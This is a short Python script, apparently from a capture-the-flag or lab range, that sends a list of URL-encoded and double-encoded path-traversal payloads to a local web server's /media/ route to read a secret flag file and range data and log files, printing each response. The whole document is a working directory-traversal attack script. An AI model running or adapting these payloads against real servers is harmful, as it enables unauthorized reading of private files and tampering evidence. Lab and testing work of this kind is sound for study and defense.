import urllib.request, urllib.error
base = 'http://127.0.0.1:8890/media/'
payloads = [
 '%2e%2e%2fsecret%2fflag.txt',
 '..%2fsecret%2fflag.txt',
 '%2e%2e%5csecret%5cflag.txt',
 '%252e%252e%252fsecret%252fflag.txt',
 '%2e%2e/%2e%2e/data/range_level.txt',
 '..%255csecret%255cflag.txt',
 '%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fdata%2frange_tamper.log',
]
for p in payloads:
    try:
        r = urllib.request.urlopen(base + p, timeout=8)
        body = r.read().decode('utf-8', 'replace')
        print(p, '->', r.status, body[:220].replace('\n', ' '))
    except urllib.error.HTTPError as e:
        print(p, '->', e.code, e.read().decode('utf-8', 'replace')[:120].replace('\n', ' '))
    except Exception as e:
        print(p, 'ERR', e)
